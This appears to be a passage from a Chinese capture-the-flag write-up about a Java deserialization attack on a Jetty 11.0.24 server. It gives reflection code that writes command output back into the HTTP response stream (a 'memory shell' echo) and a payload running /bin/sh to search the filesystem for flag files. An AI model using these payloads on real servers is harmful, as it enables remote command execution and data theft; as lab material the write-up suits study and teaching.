# 内存马回显：把执行结果写回响应流

其实更直接地，我们已经知道 Jetty 版本为 11.0.24，协议为 HTTP/1.1，可以尝试利用内存马将服务器执行结果写回到响应流中，构造payload：
```java title="Curl.java"
    Object c = Class.forName("org.eclipse.jetty.server.HttpConnection").getMethod("getCurrentConnection").invoke(null);
    Object r = c.getClass().getMethod("getHttpChannel").invoke(c);
    r = r.getClass().getMethod("getResponse").invoke(r);
    Object out = r.getClass().getMethod("getOutputStream").invoke(r);
    out.getClass().getMethod("write", byte[].class).invoke(out, (Object)"Have been written in the response stream.".getBytes());
    out.getClass().getMethod("flush").invoke(out);
```

编译后序列化。通过前面的测试得知在 /cc、/random 中 open() 操作并不执行，于是发送到 /reflect 后成功打印，反射回显建立。
列目录，读取flag：
```java title="Cat.java"
  public static void open() throws Exception {
    Process p = Runtime.getRuntime().exec(new String[]{"/bin/sh", "-c", "find / -type f -iname '*flag*' -exec grep -H flag {} \\; 2>/dev/null"});
    echo(new String(p.getInputStream().readAllBytes(), "UTF-8"));
  }
```

![memory_shell.png：内存马回显建立后列目录、读取 flag](../trace/memory_shell.png)

也可以从线程中的环境变量读：
![env.png](../trace/env.png)
